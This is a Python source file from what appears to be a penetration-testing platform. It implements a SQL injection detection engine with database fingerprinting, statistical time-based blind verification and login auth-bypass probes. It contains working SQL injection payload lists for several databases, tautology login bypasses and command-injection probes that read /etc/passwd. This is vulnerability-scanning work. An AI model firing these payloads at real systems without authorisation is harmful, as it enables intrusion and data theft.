# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_injection_engines.py
"""web_injection_engines —— 由 web_engines.py（web_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import time
from urllib.parse import urljoin
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get, async_post, is_timeout_result,
)
from vulnclaw.engines.base import BaseEngine, _parse_response, is_server_output, find_signature_outside_payload
from vulnclaw.engines.base import classify_payload_family, WafBlockTracker
from vulnclaw.core.stats import welch_significant, mean_of
from typing import Dict, List, Optional, Tuple


from .web_engines_shared import (
    _WAF_BLOCK_BAIL,
)

# P1-15b: Continuous 'unstable response' with the same parameters (0/429/5xx, including those blocked and banned as status 0)
_UNSTABLE_BAIL = 2


_FINGERPRINT_UNHELPFUL_BAIL = 3


# ----------------------------------------------------
# (Default 90s) asyncio.wait_for, timeout results in **discard the entire result** (confirmed findings are also lost).
# 3) Retain confirmed findings when the budget is exhausted and return, do not discard the entire set;
# Conclusion (probe_param is always True; fingerprint failure only downgrades to "All"), skip unchanged criteria, only save requests.
_BUDGET_RESERVE_S = 3.0
_BUDGET_MIN_TIMEOUT_S = 1.0
_BUDGET_MIN_VIABLE_S = 0.5
_BUDGET_MIN_OOB_S = 8.0
_OOB_MAX_WAIT_S = 12
# Not an extra privilege, must share the same request budget with in-band.
_OOB_RESERVE_SLOTS = 2
# Minimum retained quota for in-band probe: so small that even in-band cannot run, it is better not to do out-of-band.
# Wildcard grep probe (base + wc) also spends the same shared request budget.
_WC_RESERVE_SLOTS = 2
_BUDGET_MIN_INBAND = 2


def _resolve_deadline(kwargs) -> float:
    """本轮墙钟截止（time.monotonic 绝对时刻）。

    编排层把 deadline 灌进 kwargs；缺失时自给 settings.engine_task_timeout_s
    （脱离编排器单跑时也必须有界）。
    """
    _dl = (kwargs or {}).get('deadline')
    if _dl is None:
        return time.monotonic() + float(settings.engine_task_timeout_s or 90)
    try:
        return float(_dl)
    except (TypeError, ValueError):
        return time.monotonic() + float(settings.engine_task_timeout_s or 90)


def _budget_remaining(deadline: Optional[float]) -> float:
    """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
    if deadline is None:
        return float('inf')
    try:
        return float(deadline) - time.monotonic()
    except (TypeError, ValueError):
        return 0.0


def _converge_timeout(base_timeout, budget_left: float) -> float:
    """按剩余预算收敛单请求超时：min(base_timeout, max(1.0, 剩余预算))。

    这是本次修复的核心 —— 让引擎在 deadline 附近迅速收口返回，
    而不是挂在一条 30s 长请求上直到被外层 wait_for 砍掉整份结果。
    """
    try:
        base = float(base_timeout)
    except (TypeError, ValueError):
        base = 10.0
    try:
        left = float(budget_left)
    except (TypeError, ValueError):
        left = 0.0
    return min(base, max(_BUDGET_MIN_TIMEOUT_S, left))


# 2026-11-08 (D1): Fast failure probe selection — become a module-level pure function, can be directly asserted by the test.
# Directly 403 on the target blocked by WAF with " or " and the OR group directly, fast failure cannot get a signal in any boolean form ⇒
_TIME_PROBE_KEYS = ('SLEEP(', 'PG_SLEEP(', 'WAITFOR DELAY', 'DBMS_LOCK.SLEEP')
_DB_TIME_PREF = {
    'MySQL': ('SLEEP(',),
    'PostgreSQL': ('PG_SLEEP(',),
    'Oracle': ('DBMS_LOCK.SLEEP',),
    'SQL Server': ('WAITFOR DELAY',),
}
_FALLBACK_TIME_PREF = ('SLEEP(', 'WAITFOR DELAY')
_BOOL_PAIRS = (
    (' OR 1=1', ' OR 1=2'),
    ('AND 1=1', 'AND 1=2'),
    ('AND 1=2', 'AND 1=1'),
    ('1=1', '1=2'),
)
# Probe total limit: Quick failure optimization for 'whether to enter full scan', itself cannot become a full scan.
_FAST_FAIL_MAX_PROBES = 6

# R16q: 强特征回显探针标记 —— 命中即进快失败探针组(最多 2 条)。
_CMDI_ECHO_MARKS = ('cat /etc/passwd', 'echo test', ';id', '|id')


def select_fast_fail_probes(
    payloads: List[Tuple[str, str]],
    db_type: str = 'All',
    limit: int = _FAST_FAIL_MAX_PROBES,
) -> List[Tuple[str, str]]:
    """按方言优先级挑选快失败探针（纯函数，无 IO，可单测）。

    顺序：payloads 前两条（通常是 OR 布尔对）→ 本库方言的延时探针最多 2 条
    （排除 `SLEEP(0)` / `0:0:0` 这类对照形态：白花一次请求拿不到延时信号）
    → OR / AND 各保真、假一对。去重后截断到 `limit`。
    """
    payloads = list(payloads or [])
    probes: List[Tuple[str, str]] = list(payloads[:2])

    # R16q(2026-12-16): 强特征回显族优先 —— cat /etc/passwd / echo 类探针的响应差分或
    # 强特征判据必命中，与时间盲注探针同权重放入快失败组；慢速大响应目标(2QPS+465KB)
    # 预算稀缺，此族不进快失败组会整轮漏检（实证 natas-9，见 memory R16p）。
    for _sp, _sd in payloads:
        _s = str(_sp)
        if _CMDI_ECHO_MARKS and any(_m in _s for _m in _CMDI_ECHO_MARKS):
            if (_sp, _sd) not in probes:
                probes.append((_sp, _sd))
            if len([1 for _pp, _ in probes if any(_m in str(_pp) for _m in _CMDI_ECHO_MARKS)]) >= 2:
                break

    pref = _DB_TIME_PREF.get(db_type) or _FALLBACK_TIME_PREF
    time_probes: List[Tuple[str, str]] = []
    for _p, _d in payloads:
        _up = str(_p).upper()
        if not any(k in _up for k in _TIME_PROBE_KEYS):
            continue
        if 'SLEEP(0)' in _up or '0:0:0' in str(_p):
            continue
        if (_p, _d) not in time_probes:
            time_probes.append((_p, _d))
    # Stable sorting: This library dialect first, others as original order as a fallback (even for non-dialect targets, none should be sent).
    time_probes.sort(
        key=lambda pd: 0 if any(k in str(pd[0]).upper() for k in pref) else 1
    )
    for tp in time_probes[:2]:
        if tp not in probes:
            probes.append(tp)

    for true_mark, false_mark in _BOOL_PAIRS:
        t = f = None
        for _p, _d in payloads:
            _up = str(_p).upper()
            if t is None and true_mark in _up:
                t = (_p, _d)
            if f is None and false_mark in _up:
                f = (_p, _d)
            if t is not None and f is not None:
                break
        for cand in (t, f):
            if cand and cand not in probes:
                probes.append(cand)

    return probes[:max(1, int(limit or _FAST_FAIL_MAX_PROBES))]

# ============================================================
# ============================================================
class SQLiEngine(BaseEngine):
    """SQL注入检测引擎 - 修复版 v3.1"""

    name = "sqli"
    description = "SQL注入检测引擎 (修复版)"

    priority_params = ["id", "user", "uid", "page", "sort", "order", "cat",
                       "cid", "product", "item", "post", "news", "article",
                       "query", "search", "filter", "where", "group", "by",
                       "having", "limit", "offset", "name", "email"]

    FINGERPRINT_CACHE_TTL = 300
    NORMAL_RESP_REFRESH_INTERVAL = 60
    SQL_PARAM_BLACKLIST = ("nreum", "newrelic")
    # High recognition SQL error phrases; only these are considered errors, to avoid misjudging static content like
    # Database name mentions as errors (had caused 11 false positive error injection reports on DVWA homepage).
    SQL_ERROR_PHRASES = (
        "you have an error in your sql syntax",
        "sql syntax error",
        "unclosed quotation mark",
        "microsoft ole db provider",
        "ole db provider for odbc",
        "sqlstate",
        "ora-",
        "sqlcode",
        "mysql_fetch",
        "mysqli_query",
        "mysqli_fetch",
        "pg_query",
        "psql: error",
        "warning: mysql",
        "native error",
        "invalid query",
        "mysql server has gone away",
        "odbc driver",
        "db2 sql error",
        # SQLite/General error characteristics (Python/PHP/Node applications widely use SQLite, original phrase table missed coverage).
        "sqlite error",
        "sqlite3.operationalerror",
        "sqlite_exception",
        "near \"",
        "unterminated string literal",
        "syntax error near",
        "ambiguous column",
    )

    def __init__(self):
        super().__init__()
        self._fingerprint_cache: Dict[str, Tuple[str, float]] = {}
        self._cache_lock = asyncio.Lock()
        self._normal_resp_cache: Dict[str, Tuple[Tuple[int, str, Dict], float]] = {}
        self._normal_resp_lock = asyncio.Lock()
        logger.info(f"🔍 SQLi 指纹缓存 TTL: {self.FINGERPRINT_CACHE_TTL}s, 基线刷新间隔: {self.NORMAL_RESP_REFRESH_INTERVAL}s")

    DATABASE_FINGERPRINTS = {
        "MySQL": {"version": "SELECT @@version", "database": "SELECT database()", "user": "SELECT user()", "concat": "CONCAT", "comment": "-- ", "stacked": True},
        "PostgreSQL": {"version": "SELECT version()", "database": "SELECT current_database()", "user": "SELECT current_user", "concat": "||", "comment": "-- ", "stacked": True},
        "Oracle": {"version": "SELECT banner FROM v$version", "database": "SELECT sys_context('userenv','db_name') FROM dual", "user": "SELECT user FROM dual", "concat": "||", "comment": "--", "stacked": False},
        "SQL Server": {"version": "SELECT @@version", "database": "SELECT DB_NAME()", "user": "SELECT SYSTEM_USER", "concat": "+", "comment": "--", "stacked": True},
        "SQLite": {"version": "SELECT sqlite_version()", "database": "SELECT file", "user": "SELECT 'sqlite'", "concat": "||", "comment": "--", "stacked": False}
    }

    COMMON_PAYLOADS = [
        # ========================================================
        # 2026-11-08 Fix (numeric injection missed) - Order is priority: 'putting in' does not equal 'sent out'.
        # Therefore, numeric form must be at the beginning.
        # ========================================================
        # (?id=1 Directly concatenated into SQL) Quotes cause the statement to error and the response to be swallowed into an empty body
        # ⚠️ Another pitfall: `build_attack_url` **replaces** parameter values instead of appending,
        # Therefore, the payload must have a leading number (`1 OR 1=1`),
        ("1 OR 1=1", "数值布尔真(OR,基线上)"),
        ("1 OR 1=2", "数值布尔假(OR,基线上)"),
        ("2 AND 1=1", "数值布尔真(AND,基线上)"),
        ("2 AND 1=2", "数值布尔假(AND,基线上)"),
        ("1 AND 1=1", "数值布尔真(AND,基线下)"),
        ("1 AND 1=2", "数值布尔假(AND,基线下)"),
        # R16as(2026-12-20, natas-17 双引号闭合形态 MISS 实证)：双引号 OR 时间探针。
        # 靶侧取证（natas17）：`username=" OR SLEEP(5)#` 两次实测挂死 20.9s/21.5s（status=0 超时形态），
        # 而旧载荷表 `" AND SLEEP` 双引号族 0 变体 ⇒ 引擎两轮扫描全表无差异（identify MySQL 后仍 0 findings）。
        # 位置约束：standard 档 payload_limit=10 ⇒ 必须落在 COMMON 前 10 条内才能活过 _get_payloads_for_db
        # 的 unique[:max_count] 截断（实测放在 SLEEP 对之后 = index 10 恰被切掉），且 select_fast_fail_probes
        # 的 time_probes[:2] 才能选到它（MySQL 方言 SLEEP 族排序 0 优先于 WAITFOR）。
        ('" OR SLEEP(5)#', "MySQL时间盲注(双引号闭合)"),
        # Directly errors on numeric parameters (body is empty), stacked form tested +5.3s stable reproduction
        ("1;WAITFOR DELAY '0:0:5'--", "MSSQL堆叠时间(数值参数)"),
        ("1;WAITFOR DELAY '0:0:0'--", "MSSQL堆叠时间对照"),
        ("1 AND SLEEP(5)", "MySQL时间盲注(数值参数)"),
        ("1 AND SLEEP(0)", "MySQL时间盲注对照(数值参数)"),
        ("1'1", "数字自逆布尔"),
        ("1'2", "数字自逆布尔对比"),
        ("1'OR 1=1", "无空格OR布尔"),
        ("1'OR 1=2", "无空格OR布尔对比"),
        ("1' AND SLEEP(5)", "时间盲注-无注释"),
        ("' OR '1'='1", "经典布尔绕过"),
        ("1' AND '1'='1", "闭合绕过"),
        ("1' AND '1'='2", "布尔对比"),
        ("'", "单引号探测"),
        ('"', "双引号探测"),
    ]

    MYSQL_PAYLOADS = [
        ("1' AND SLEEP(5)", "时间盲注-无注释"),
        ("1' AND SLEEP(5)--", "MySQL时间盲注(5s)"),
        ("' OR SLEEP(5)#", "MySQL时间盲注变体"),
        ("1' AND extractvalue(1,concat(0x7e,version()))--", "MySQL报错注入"),
        ("1' AND updatexml(1,concat(0x7e,version()),1)--", "MySQL报错注入"),
        ("1' UNION SELECT NULL--", "UNION探测列数"),
        ("1' UNION SELECT NULL,NULL--", "UNION两列"),
        ("1' UNION SELECT NULL,NULL,NULL--", "UNION三列"),
        ("1' UNION SELECT NULL,NULL,NULL,NULL--", "UNION四列"),
        ("1' UNION SELECT @@version--", "UNION获取版本"),
        ("1' UNION SELECT database()--", "UNION获取数据库"),
        ("1' UNION SELECT user()--", "UNION获取用户"),
        ("1'/**/OR/**/'1'='1", "注释绕过"),
        ("1'%0AOR%0A'1'='1", "换行绕过"),
        ("1'||'1'='1", "字符串拼接"),
    ]

    POSTGRESQL_PAYLOADS = [
        ("1' AND pg_sleep(5)--", "PostgreSQL时间盲注"),
        ("1' AND 1=CAST(version() AS int)--", "PostgreSQL报错"),
        ("1' UNION SELECT NULL,version()--", "UNION版本"),
        ("1' UNION SELECT NULL,current_database()--", "UNION数据库"),
    ]

    ORACLE_PAYLOADS = [
        ("1' AND DBMS_LOCK.SLEEP(5)--", "Oracle时间盲注"),
        ("1' AND 1=dbms_pipe.receive_message('R',5)--", "Oracle时间盲注"),
        ("1' UNION SELECT NULL,version() FROM dual--", "UNION版本"),
        ("1' UNION SELECT NULL,user() FROM dual--", "UNION用户"),
    ]

    MSSQL_PAYLOADS = [
        ("1' WAITFOR DELAY '0:0:5'--", "MSSQL时间盲注"),
        ("1' AND 1=CONVERT(int,@@version)--", "MSSQL报错注入"),
        ("1' UNION SELECT NULL,@@version--", "UNION版本"),
        ("1' UNION SELECT NULL,DB_NAME()--", "UNION数据库"),
    ]

    def _get_payloads_for_db(self, db_type: str, param: str = None, max_count: int = None) -> List[Tuple[str, str]]:
        if max_count is None:
            max_count = self.max_payloads

        all_payloads = self.COMMON_PAYLOADS.copy()

        if db_type == "MySQL":
            all_payloads.extend(self.MYSQL_PAYLOADS)
        elif db_type == "PostgreSQL":
            all_payloads.extend(self.POSTGRESQL_PAYLOADS)
        elif db_type == "Oracle":
            all_payloads.extend(self.ORACLE_PAYLOADS)
        elif db_type == "SQL Server":
            all_payloads.extend(self.MSSQL_PAYLOADS)
        else:
            all_payloads.extend(self.MYSQL_PAYLOADS)
            all_payloads.extend(self.POSTGRESQL_PAYLOADS)
            all_payloads.extend(self.ORACLE_PAYLOADS)
            all_payloads.extend(self.MSSQL_PAYLOADS)

        seen = set()
        unique = []
        for p, d in all_payloads:
            if p not in seen:
                seen.add(p)
                unique.append((p, d))

        if param:
            param_lower = param.lower()
            matched = []
            unmatched = []
            for p, d in unique:
                if param_lower in p.lower() or any(kw in d.lower() for kw in ['id', 'user', 'uid']):
                    matched.append((p, d))
                else:
                    unmatched.append((p, d))
            unique = matched + unmatched

        return unique[:max_count]

    async def _get_fresh_normal_response(self, url: str, session, deadline: Optional[float] = None) -> Optional[Tuple[int, str, Dict]]:
        try:
            resp = await async_get(
                url, session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True,
            )
            if isinstance(resp, tuple) and len(resp) >= 2:
                status = resp[0]
                text = resp[1] if resp[1] else ""
                headers = resp[2] if len(resp) > 2 else {}
                if status in (200, 301, 302, 307):
                    return (status, text, headers)
                else:
                    return (200, "", {})
        except Exception as e:  # noqa: BLE001
            logger.debug(f"获取正常响应失败: {e}")
        return None

    async def _get_normal_response(self, url: str, session, force_refresh: bool = False, deadline: Optional[float] = None) -> Tuple[int, str, Dict]:
        async with self._normal_resp_lock:
            now = time.time()
            if url in self._normal_resp_cache and not force_refresh:
                cached_resp, timestamp = self._normal_resp_cache[url]
                if now - timestamp < self.NORMAL_RESP_REFRESH_INTERVAL:
                    return cached_resp

        fresh = await self._get_fresh_normal_response(url, session, deadline=deadline)
        if fresh:
            async with self._normal_resp_lock:
                self._normal_resp_cache[url] = (fresh, time.time())
            return fresh

        return (200, "", {})

    async def _fingerprint_db(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        deadline: Optional[float] = None
    ) -> Tuple[str, bool]:
        """指纹识别数据库类型 - 修复：增加缓存检查"""
        cache_key = f"{url}_{param}"

        async with self._cache_lock:
            if cache_key in self._fingerprint_cache:
                db_type, timestamp = self._fingerprint_cache[cache_key]
                if time.time() - timestamp < self.FINGERPRINT_CACHE_TTL:
                    return db_type, True

        normal = await self._get_normal_response(url, session, deadline=deadline)
        normal_status, normal_text = normal[0], normal[1]
        normal_len = len(normal_text)

        finger_payloads = [
            ("' AND 1=1-- ", ["MySQL", "PostgreSQL", "SQL Server"]),
            ("' AND 1=1-- -", ["PostgreSQL"]),
            ("' AND 1=1#", ["MySQL"]),
            ("' AND 1=1/*", ["Oracle"]),
            ("' AND 1=1--", ["SQL Server"]),
            ("' OR 1=1--", ["MySQL", "PostgreSQL", "SQL Server"]),
        ]

        _unhelpful = 0
        for fp_payload, possible_dbs in finger_payloads:
            # P1-15b: When the target is uncooperative (WAF/limiting/blocking → response has no similarity with baseline)
            if _unhelpful >= _FINGERPRINT_UNHELPFUL_BAIL:
                logger.debug(f"[{self.name}] 指纹探测连续 {_unhelpful} 次无有效响应，提前终止")
                break
            if _budget_remaining(deadline) <= 0:
                logger.debug(f"[{self.name}] 指纹阶段预算耗尽，放弃数据库指纹（降级为 All）")
                break
            try:
                test_url = build_attack_url(url, param, fp_payload, parsed_query)
                resp = await async_get(
                    test_url, session=session,
                    timeout=_converge_timeout(5, _budget_remaining(deadline)),
                    no_retry=True,
                )
                if isinstance(resp, tuple) and len(resp) >= 2:
                    status, text = resp[0], resp[1] if resp[1] else ""
                else:
                    _unhelpful += 1
                    continue

                if status == normal_status and abs(len(text) - normal_len) < 50:
                    error_payloads = {
                        "MySQL": "1' AND extractvalue(1,concat(0x7e,version()))-- ",
                        "PostgreSQL": "1' AND 1=CAST(version() AS int)-- ",
                        "Oracle": "1' AND 1=ctxsys.drithsx.sn(1,version())-- ",
                        "SQL Server": "1' AND 1=CONVERT(int,@@version)-- ",
                    }
                    for db_type, err_payload in error_payloads.items():
                        if db_type not in possible_dbs:
                            continue
                        if _budget_remaining(deadline) <= 0:
                            break
                        err_url = build_attack_url(url, param, err_payload, parsed_query)
                        err_resp = await async_get(
                            err_url, session=session,
                            timeout=_converge_timeout(5, _budget_remaining(deadline)),
                            no_retry=True,
                        )
                        if isinstance(err_resp, tuple) and len(err_resp) >= 2:
                            err_text = err_resp[1] if err_resp[1] else ""
                        else:
                            continue
                        if "SQL" in err_text or "syntax" in err_text or db_type.lower() in err_text.lower():
                            async with self._cache_lock:
                                self._fingerprint_cache[cache_key] = (db_type, time.time())
                            logger.info(f"[{self.name}] 识别数据库: {db_type}")
                            return db_type, True
                else:
                    _unhelpful += 1
            except Exception:  # noqa: BLE001
                logger.debug("suppressed exception (engine audit)")

        logger.debug(f"[{self.name}] 数据库指纹识别失败，返回 Unknown")
        return "Unknown", False

    def _matched_sql_error_phrases(self, text: str):
        """返回响应中命中的报错短语列表（空即无）。仅匹配高辨识度短语。"""
        if not text:
            return []
        tl = text.lower()
        return [p for p in self.SQL_ERROR_PHRASES if p in tl]

    def _has_sql_error(self, text: str) -> bool:
        return bool(self._matched_sql_error_phrases(text))

    def _extract_sql_error(self, text: str) -> str:
        if not text:
            return ""
        patterns = [
            r'SQL syntax.*?([^<"\n]{20,})',
            r'ERROR.*?([^<"\n]{20,})',
            r'Exception.*?([^<"\n]{20,})',
            r'ORA-[0-9]{5}.*?([^<"\n]{20,})',
            r'SQLSTATE.*?([^<"\n]{20,})',
            r'Warning.*?([^<"\n]{20,})',
            r'PostgreSQL.*?ERROR.*?([^<"\n]{20,})',
        ]
        for pattern in patterns:
            match = re.search(pattern, text, re.I)
            if match:
                return match.group(1).strip()[:100]
        lines = text.split('\n')
        for line in lines:
            if any(kw in line.lower() for kw in ['sql', 'error', 'exception', 'warning', 'mysql', 'postgres', 'oracle']):
                return line.strip()[:100]
        return "检测到 SQL 错误特征"

    def _digits_only_diff(self, text_a, text_b) -> bool:
        """线2.1：A/B 仅数字令牌差异检测。

        无特征布尔对在 WAF 过滤下常只差一个数字（"2 rows" vs "0 rows"），
        字符级 difflib(0.15) 对这类差异不敏感（ratio≈0.82 → diff 0.11 < 0.15）。
        若两份响应去数字后的骨架完全一致、且数字令牌集合不同 → 判定布尔差异成立。
        骨架一致约束严格：调用方需先 strip_payload_reflection，否则回显型目标
        （httpbin 类）攻击/逆命题响应仅差回显的 payload 数字，会误判成立。
        """
        if not text_a or not text_b:
            return False
        ta, tb = str(text_a), str(text_b)
        a_digits = set(re.findall(r'\d+', ta))
        b_digits = set(re.findall(r'\d+', tb))
        if not a_digits or not b_digits or a_digits == b_digits:
            return False
        return re.sub(r'\d+', '#', ta) == re.sub(r'\d+', '#', tb)

    def _boolean_reverse_baseline_signature(
        self,
        normal_resp: Tuple[int, str, Dict],
        attack_text: str,
        reverse_text: str,
        payload: str,
        reverse_payload: str,
    ) -> Tuple[bool, str, float, float]:
        """布尔盲注的**语义签名**：真命题偏离基线，逆命题回到基线。

        2026-11-08 新增（ReadNews.aspx?id= 漏报的最后一环）。此前唯一能"确认"
        布尔盲注的路径是 `_digits_only_diff`（要求两侧去数字后骨架完全一致），
        它只覆盖"2 rows vs 0 rows"这类**同构**响应。真实靶场里更常见的是
        **行数不同导致整段 HTML 长度级差异**（实测 `1 OR 1=1` 22936B vs
        `1 OR 1=2` 13528B），骨架必然不同 ⇒ 该判据失效 ⇒ 落到反射验证 ⇒
        盲注本来就没有回显 ⇒ 一律降级"疑似"。**判据缺一条，真洞只能报 Medium 疑似。**

        本判据不是放宽，而是补上语义约束（三条同时成立，任一不满足即不确认）：
        ① 攻击侧显著偏离基线（>=30%）；
        ② 逆命题**回到基线**（<=15%）——这一条是反射/SPA 噪声判不了假的：
           回显型目标的差异随输入线性变化，逆命题不会恰好回到基线；
        ③ 两侧差值的**落差**（attack_diff - reverse_diff >= 20 个百分点），
           排除"两侧都偏离基线但幅度不同"的抖动形态。

        返回 (是否成立, 说明, attack_diff, reverse_diff)。
        """
        try:
            a_diff = 0.0
            r_diff = 0.0
            _a_has, a_diff = self.has_response_diff(
                normal_resp,
                (200, self.strip_payload_reflection(attack_text or "", payload), {}),
                threshold=0.15,
            )
            _r_has, r_diff = self.has_response_diff(
                normal_resp,
                (200, self.strip_payload_reflection(reverse_text or "", reverse_payload), {}),
                threshold=0.15,
            )
        except Exception as e:  # noqa: BLE001
            logger.debug(f"布尔签名判定异常（按不成立处理）: {e}")
            return False, "signature_error", 0.0, 0.0

        if a_diff < 0.30:
            return False, f"攻击侧偏离不足({a_diff:.1%}<30%)", a_diff, r_diff
        if r_diff > 0.15:
            return False, f"逆命题未回基线({r_diff:.1%}>15%)", a_diff, r_diff
        if (a_diff - r_diff) < 0.20:
            return False, f"两侧落差不足({a_diff - r_diff:.1%}<20pp)", a_diff, r_diff
        return True, f"真命题偏离 {a_diff:.1%} / 逆命题回基线 {r_diff:.1%}", a_diff, r_diff

    def _generate_reverse_payload(self, payload: str) -> Optional[str]:
        for pattern, replacement in [
            # Must be placed before generalized patterns like "1=1"/"1=2" ("1'OR 1=1" contains "1=1");
            ("1'OR 1=1", "1'OR 1=2"),
            ("1'OR 1=2", "1'OR 1=1"),
            ("1'1", "1'2"),
            ("1'2", "1'1"),
            ("1=1", "1=2"),
            ("1=2", "1=1"),
            ("OR '1'='1", "OR '1'='2"),
            ("OR 1=1", "OR 1=2"),
            ("AND '1'='1", "AND '1'='2"),
            ("AND 1=1", "AND 1=2"),
            ("SLEEP(5)", "SLEEP(0)"),
            ("pg_sleep(5)", "pg_sleep(0)"),
            ("WAITFOR DELAY '0:0:5'", "WAITFOR DELAY '0:0:0'"),
            ("UNION SELECT", "UNION SELECT NULL WHERE 1=2"),
        ]:
            if pattern in payload:
                return payload.replace(pattern, replacement)

        if "'" in payload or '"' in payload:
            digits = re.findall(r'\d+', payload)
            if digits:
                last = digits[-1]
                try:
                    new_val = str(int(last) + 1 if last.isdigit() else 1)
                    return payload.replace(last, new_val, -1)
                except Exception:  # noqa: BLE001
                    logger.debug("suppressed exception (engine audit)")
        # Different syntax detection between '"' and "'": echo/error-based targets (httpbin) are inherently different;
        return None

    async def _verify_time_based(
        self,
        url: str,
        param: str,
        payload_sleep: str,
        payload_no_sleep: str,
        parsed_query: str,
        session,
        sleep_seconds: int = 5,
        deadline: Optional[float] = None,
    ) -> Tuple[bool, float]:
        """验证时间盲注 —— 2026-09-15 统计化（P2-①）。

        旧逻辑：1 次基线 + 1 次 A/B，阈值 = baseline_rtt + 1.0（手拍）。
        一次 2.7s 的网络尖峰（TLS 握手/代理冷启动）即可越过，把抖动判成注入。

        新逻辑：3 次基线 + 2 次注入 + 2 次对照（无 sleep 的同构 payload），
        用 Welch t 检验（core.stats，双侧 p≈0.02）判断"注入组显著慢于对照"，
        同时要求实用差值下限 max(1.5s, sleep*0.4)——统计显著但幅度无意义
        （如 0.3s 的"显著差异"）不进报告。保留两条旧语义兜底：
        ①注入请求超时而对照正常 → 强信号；②样本不足 → 旧单次判据（fail-safe）。
        """
        # Baseline 1 time: Used only for fail-safe safety threshold. Multiple sampling must be left for "potential hits";
        _left = _budget_remaining(deadline)
        if deadline is not None and _left <= 0:
            self.log_debug(f"时间盲注验证预算耗尽（{param}），跳过（物理慢段最后做）")
            return False, 0.0
        baseline_start = time.time()
        try:
            await async_get(
                url, session=session,
                timeout=_converge_timeout(3, _budget_remaining(deadline)),
                no_retry=True,
            )
            baseline_rtt = time.time() - baseline_start
        except Exception:  # noqa: BLE001
            baseline_rtt = 0.5
        threshold = baseline_rtt + 1.0

        url_sleep = build_attack_url(url, param, payload_sleep, parsed_query)
        url_no_sleep = build_attack_url(url, param, payload_no_sleep, parsed_query)

        try:
            treatment: List[float] = []
            control: List[float] = []
            t0 = time.time()
            _r_sleep = await async_get(
                url_sleep, session=session,
                timeout=_converge_timeout(sleep_seconds + 5, _budget_remaining(deadline)),
                no_retry=True,
            )
            # See docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— Timeout is the **return value** status=0, not an exception, hence explicit determination is required (the previous `excep...
            treatment.append(
                float(sleep_seconds + 4) if is_timeout_result(_r_sleep) else time.time() - t0
            )
            t0 = time.time()
            _r_nosleep = await async_get(
                url_no_sleep, session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True,
            )
            control.append(10.0 if is_timeout_result(_r_nosleep) else time.time() - t0)

            quick_diff = mean_of(treatment) - mean_of(control)
            if quick_diff <= threshold:
                return False, quick_diff

            t0 = time.time()
            _r_sleep2 = await async_get(
                url_sleep, session=session,
                timeout=_converge_timeout(sleep_seconds + 5, _budget_remaining(deadline)),
                no_retry=True,
            )
            # Same as the first round: Timeout is the return value, and explicit determination is required (the original `except asyncio.TimeoutError` was never reachable).
            treatment.append(
                float(sleep_seconds + 4) if is_timeout_result(_r_sleep2) else time.time() - t0
            )
            t0 = time.time()
            _r_nosleep2 = await async_get(
                url_no_sleep, session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True,
            )
            control.append(10.0 if is_timeout_result(_r_nosleep2) else time.time() - t0)

            diff = mean_of(treatment) - mean_of(control)

            # Old semantics fallback 1: Injection request timeout (delay >= timeout) and control group is normal → strong signal
            if any(t >= sleep_seconds + 3 for t in treatment) and \
                    control and mean_of(control) < max(2.0, sleep_seconds * 0.5):
                return True, diff

            sig, t_val = welch_significant(treatment, control)
            if sig and diff >= 1.5:
                return True, diff
            if t_val == 0.0 and diff > threshold:
                return True, diff
            return False, diff

        except Exception as e:  # noqa: BLE001
            logger.debug(f"时间盲注验证异常: {e}")
            return False, 0.0

    # ---------- 族5: 登录表单 auth-bypass 业务判据探针 (natas14 假登录绕过) ----------
    # R16s(2026-12-16): 补 "denied"/"forbidden"/"login failed" —— natas14 拒绝文案是
    # "Access denied!"，旧词表无 denied ⇒ base_fail=False 直接 return None，探针从未发出
    # （实测基线含 Access denied!，注入 "' or 1=1 -- -" 后返回 Successful login!）。
    _AUTHBYPASS_FAIL_WORDS = ("incorrect", "wrong", "invalid", "failed", "error", "try again",
                              "not found", "no such user", "denied", "forbidden", "login failed")
    _AUTHBYPASS_SUCCESS_WORDS = ("successful", "welcome", "logged in", "logged_in", "access granted", "authenticated", "greeting", "release", "password is", "the password for natas")
    _AUTHBYPASS_PAYLOADS = ('" or 1=1 -- -', "' or 1=1 -- -", '" or "a"="a', "' or '1'='1")

    def _looks_like_login_form(self, text: str) -> bool:
        """判定页面是否含登录表单（含口令输入位）。

        R16s(2026-12-16): 旧实现只认 `type="password"`，但 natas14 的登录框是
        `<input name="password">`（无 type 属性，浏览器默认 text 仍会被服务端当口令读）。
        ⇒ 旧判据 looks=False ⇒ auth-bypass / truncation 探针从未发出。
        现同时认 name/id 命中 password/passwd/pwd 的输入位。
        """
        if not text or "<form" not in text.lower():
            return False
        low = text.lower()
        if ('type="password"' in low or "type='password'" in low or "type=password" in low):
            return True
        return re.search(r'<input[^>]*(name|id)\s*=\s*["\']?(pass|passwd|pwd|password)', low) is not None

    def _extract_form_fields(self, text: str) -> Tuple[str, Dict[str, str]]:
        """从登录表单提取 (form_action, 非 password 非 submit 字段 dict)。"""
        m = re.search(r'<form[^>]*action=["\']?([^"\' >]+)', text, re.I)
        action = m.group(1) if m else ""
        fields: Dict[str, str] = {}
        for im in re.finditer(r'<input[^>]*>', text, re.I):
            tag = im.group(0)
            nm = re.search(r'name=["\']?([^"\' >]+)', tag, re.I)
            if not nm:
                continue
            name = nm.group(1)
            low = tag.lower()
            if 'type="password"' in low or "type='password'" in low or 'type="submit"' in low:
                continue
            if 'type="hidden"' in low:
                hv = re.search(r'value=["\']?([^"\']*)', tag, re.I)
                fields[name] = hv.group(1) if hv else ""
            else:
                fields.setdefault(name, "probeuser")
        return action, fields

    def _detect_post_form(self, text: str) -> Optional[Tuple[str, Dict[str, str]]]:
        """A线(2026-12-16): 探测 POST 表单注入位（自包含实现，SQLiEngine）。仅当页面含显式
        method="post" 的 <form> 时返回 (action, fields)；无 method(HTML 默认 GET)或显式 get
